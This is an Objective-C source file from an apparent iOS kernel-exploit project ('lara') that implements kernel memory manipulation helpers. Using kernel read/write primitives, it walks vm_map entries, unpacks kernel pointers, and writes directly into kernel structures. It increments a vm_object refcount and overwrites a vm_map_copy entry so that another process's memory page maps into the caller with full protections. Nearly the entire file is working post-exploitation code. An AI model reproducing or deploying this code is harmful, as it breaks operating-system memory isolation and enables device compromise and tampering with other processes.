#include "../LaraKRW_prefix.h"
//
//  vm.m
//  lara
//
//  Ported from kernel-exploit helper
//

#import <Foundation/Foundation.h>
#import "lk_RemoteCall.h"
#import "lk_vm.h"
#import "../lk_offsets.h"
#import "../krw_bridge.h"
#import "../lk_utils.h"
#include "../offsets_profile.h"

#define VM_PAGE_PACKED_PTR_BITS                         31
#define VM_PAGE_PACKED_PTR_SHIFT                        6
#define VM_KERNEL_POINTER_SIGNIFICANT_BITS              38
#define PAGE_MASK_K                                     (PAGE_SIZE - 1ULL)

extern kern_return_t mach_vm_allocate(task_t task, mach_vm_address_t *addr, mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t addr, mach_vm_size_t size);
extern kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

uint64_t vmmapgetheader(uint64_t vmmaptptr) {
    return vmmaptptr + off_vm_map_hdr;
}

uint64_t vmmapheadergetfirstentry(uint64_t vmheaderptr) {
    return ds_kreadptr(vmheaderptr + off_vm_map_header_links_next);
}

uint64_t vmmapheadergetnextentry(uint64_t vmentryptr) {
    return ds_kreadptr(vmentryptr + off_vm_map_entry_links_next);
}

uint32_t vmmapheadergetnentries(uint64_t vmheaderptr) {
    return ds_kread32(vmheaderptr + off_vm_map_header_nentries);
}

void vmentrygetrange(uint64_t vmentryptr, uint64_t *startaddrout, uint64_t *endaddrout) {
    uint64_t range[2];
    ds_kreadbuf(vmentryptr + 0x10, &range[0], sizeof(range));
    if (startaddrout) *startaddrout = range[0];
    if (endaddrout) *endaddrout = range[1];
}

void vmmapiterateentries(uint64_t vmmaptptr, void (^itblock)(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop)) {
    uint64_t header = vmmapgetheader(vmmaptptr);
    uint64_t entry = vmmapheadergetfirstentry(header);
    for (int i = 0; i < 100000 && entry != 0; i++) {
        // The circular list sentinel is the vm_map header itself; never treat
        // it as a vm_map_entry (it made vmgetptr read 0 at +0x28).
        if (entry == vmmaptptr || entry == header) break;
        uint64_t start = 0, end = 0;
        vmentrygetrange(entry, &start, &end);
        BOOL stop = NO;
        itblock(start, end, entry, &stop);
        if (stop) break;
        uint64_t next = vmmapheadergetnextentry(entry);
        if (!next || next == entry || next == vmmaptptr || next == header) break;
        entry = next;
    }
}

uint64_t vmmapfindentry(uint64_t vmmaptptr, uint64_t address) {
    __block uint64_t found_entry = 0;
    vmmapiterateentries(vmmaptptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address >= start && address < end) {
            found_entry = entry;
            *stop = YES;
        }
    });
    return found_entry;
}

bool VM_PACKING_IS_BASE_RELATIVE(struct vmpackingparams *p) {
    return (p->vmpp_bits + p->vmpp_shift) <= VM_KERNEL_POINTER_SIGNIFICANT_BITS;
}

uint64_t vmunpackptr(uint64_t packed, struct vmpackingparams *params) {
    if (!params->vmpp_base_relative) {
        int64_t addr = (int64_t)packed;
        addr <<= (64 - params->vmpp_bits);
        addr >>= (64 - params->vmpp_bits - params->vmpp_shift);
        return (uint64_t)addr;
    }
    
    if (packed) {
        return (packed << params->vmpp_shift) + params->vmpp_base;
    }
    
    return 0;
}

uint64_t vmpackptr(uint64_t ptr, struct vmpackingparams *params) {
    if (!params->vmpp_base_relative) {
        return ptr >> params->vmpp_shift;
    }
    
    if (ptr) {
        return (ptr - params->vmpp_base) >> params->vmpp_shift;
    }
    
    return 0;
}

uint64_t VME_OFFSET(uint64_t vmeoffraw) {
    return vmeoffraw << 12;
}

bool vmmapentryneedsfault(uint64_t vmMap, uint64_t address, uint32_t *out_prot) {
    uint64_t entryaddr = vmmapfindentry(vmMap, address);
    if (!entryaddr) return false;
    uint64_t raw = 0, flagsq = 0;
    if (!ds_kread64_checked(entryaddr + 0x28, &raw)) return false;
    if (raw != 0) return false;  // object/submap tag present; nothing to fault
    if (out_prot) {
        uint32_t flags = 0;
        if (ds_kread64_checked(entryaddr + 0x38, &flagsq)) flags = (uint32_t)flagsq;
        *out_prot = (flags >> 4) & 7;  // 1=READ 2=WRITE 4=EXEC
    }
    return true;
}

struct vmobj vmgetptr(uint64_t map, uint64_t address) {
    struct vmobj result = {0};
    uint64_t entryaddr = vmmapfindentry(map, address);
    if (!entryaddr) { printf("(vm) vmmapfindentry failed\n"); return result; }
    struct vmmapentry entry = {0};
    ds_kreadbuf(entryaddr, &entry, sizeof(entry));
    uint64_t raw = entry.vme_object_value;
    if (raw == 0) {
        // 27.0 entry+0x28 is a 64-bit TAGGED pointer. raw==0 is
        // VM_OBJECT_NULL: an anonymous mapping whose page has not faulted yet.
        printf("(vm) VM_OBJECT_NULL entry=0x%llx addr=0x%llx start=0x%llx end=0x%llx (unfaulted anon)\n",
               (unsigned long long)entryaddr, (unsigned long long)address,
               (unsigned long long)entry.vme_start, (unsigned long long)entry.vme_end);
        fflush(stdout);
        return result;
    }
    uint64_t tag = raw & 3ULL;
    if (tag == 3) {
        printf("(vm) submap entry raw=0x%llx submap=0x%llx addr=0x%llx\n",
               (unsigned long long)raw, (unsigned long long)(raw & ~3ULL),
               (unsigned long long)address);
        fflush(stdout);
        return result;
    }
    if (tag == 1) {
        printf("(vm) kernel_object entry raw=0x%llx addr=0x%llx (not mappable)\n",
               (unsigned long long)raw, (unsigned long long)address);
        fflush(stdout);
        return result;
    }
    if (tag != 0) {
        printf("(vm) unsupported object tag=%llu raw=0x%llx entry=0x%llx\n",
               (unsigned long long)tag, (unsigned long long)raw,
               (unsigned long long)entryaddr);
        fflush(stdout);
        return result;
    }
    uint64_t obj = lara_profile_preserve_ptr(raw & ~3ULL);  // direct vm_object*, already 4-byte aligned
    if (!obj || !lara_profile_is_kptr(obj)) {
        printf("(vm) invalid object addr=0x%llx start=0x%llx end=0x%llx raw=0x%llx alias=0x%llx flags=0x%x\n",
               (unsigned long long)entryaddr, (unsigned long long)entry.vme_start,
               (unsigned long long)entry.vme_end, (unsigned long long)raw,
               (unsigned long long)entry.vme_alias_offset, entry.vme_flags);
        for (int q = 0; q < 8; q++) {
            uint64_t qv = 0;
            ds_kread64_checked(entryaddr + (uint64_t)q * 8, &qv);
            printf("(vm)   entry+0x%02x = 0x%016llx\n", q * 8, (unsigned long long)qv);
        }
        fflush(stdout);
        return result;
    }
    uint64_t objoffs = entry.vme_alias_offset & ~0xfffULL;
    result.vmAddress = address;
    result.address = obj;
    result.objectOffset = objoffs;
    result.entryOffset = address - entry.vme_start + objoffs;
    return result;
}

struct vmshmem vmcreateshmemwithobj(struct vmobj *object) {
    struct vmshmem shmem = {0};
    uint64_t size = ds_kread64(object->address + off_vm_object_vo_un1_vou_size);
    size = mach_vm_round_page(size);
    uint64_t roundedsize = mach_vm_round_page(size);
    mach_vm_address_t localaddr = 0;
    kern_return_t ret = mach_vm_allocate(mach_task_self_, &localaddr, roundedsize, VM_FLAGS_ANYWHERE);
    if (ret != KERN_SUCCESS) { printf("(vm) mach_vm_allocate failed: %s\n", mach_error_string(ret)); return shmem; }
    mach_port_t memobj = MACH_PORT_NULL;
    memory_object_size_t entrysize = roundedsize;
    ret = mach_make_memory_entry_64(mach_task_self_, &entrysize, (memory_object_offset_t)localaddr, VM_PROT_READ | VM_PROT_WRITE, &memobj, MACH_PORT_NULL);
    if (ret != KERN_SUCCESS) { printf("(vm) mach_make_memory_entry_64 failed: %s\n", mach_error_string(ret)); mach_vm_deallocate(mach_task_self_, localaddr, roundedsize); return shmem; }
    uint64_t shmemnamedentry = task_get_ipc_port_kobject(task_self(), memobj);
    uint64_t shmemvmcopy = ds_kread64(shmemnamedentry + 0x10);
    uint64_t nextaddr = ds_kread64(shmemvmcopy + 0x00);
    if (!nextaddr) { printf("(vm) vm_map_copy first entry null\n"); mach_vm_deallocate(mach_task_self_, localaddr, roundedsize); return shmem; }
    struct vmmapentry entry = {0};
    ds_kreadbuf(nextaddr, &entry, sizeof(entry));
    uint64_t raw = entry.vme_object_value;
    uint64_t rawobj = lara_profile_preserve_ptr(raw & ~3ULL);
    if (raw == 0 || (raw & 3ULL) != 0 || !lara_profile_is_kptr(rawobj)) {
        printf("(vm) copy entry is not a normal vm_object raw=0x%llx\n", (unsigned long long)raw);
        mach_vm_deallocate(mach_task_self_, localaddr, roundedsize);
        return shmem;
    }
    uint32_t refcount = ds_kread32(object->address + off_vm_object_ref_count);
    ds_kwrite32(object->address + off_vm_object_ref_count, refcount + 1);
    // 27.0 entry+0x28 is a direct tagged 64-bit pointer; tag 0 = vm_object*.
    entry.vme_object_value = object->address & ~3ULL;
    entry.vme_alias_offset = (object->objectOffset & ~0xfffULL) | (entry.vme_alias_offset & 0xfffULL);
    ds_kwritezoneelement(nextaddr, &entry, sizeof(entry));
    mach_vm_address_t mappedaddr = 0;
    vm_prot_t curprot = VM_PROT_ALL | VM_PROT_IS_MASK;
    vm_prot_t maxprot = VM_PROT_ALL | VM_PROT_IS_MASK;
    ret = mach_vm_map(mach_task_self_, &mappedaddr, PAGE_SIZE, 0, VM_FLAGS_ANYWHERE, memobj, (memory_object_offset_t)object->entryOffset, FALSE, curprot, maxprot, VM_INHERIT_NONE);
    if (ret != KERN_SUCCESS) { printf("(vm) mach_vm_map failed: %s\n", mach_error_string(ret)); mappedaddr = 0; }
    ret = mach_vm_deallocate(mach_task_self_, localaddr, roundedsize);
    if (ret != KERN_SUCCESS) { printf("(vm) mach_vm_deallocate failed: %s\n", mach_error_string(ret)); }
    shmem.port = (uint64_t)memobj;
    shmem.remoteAddress = object->vmAddress;
    shmem.localAddress = (uint64_t)mappedaddr;
    shmem.used = (mappedaddr != 0);
    return shmem;
}

struct vmshmem vmmapremotepage(uint64_t vmmap, uint64_t address) {
    struct vmshmem shmem = {0};
    struct vmobj vmobject = vmgetptr(vmmap, address);
    if (!vmobject.address) {
        printf("(vm) failed to get vm object for 0x%llx\n", (unsigned long long)address);
        return shmem;
    }
 
    return vmcreateshmemwithobj(&vmobject);
}
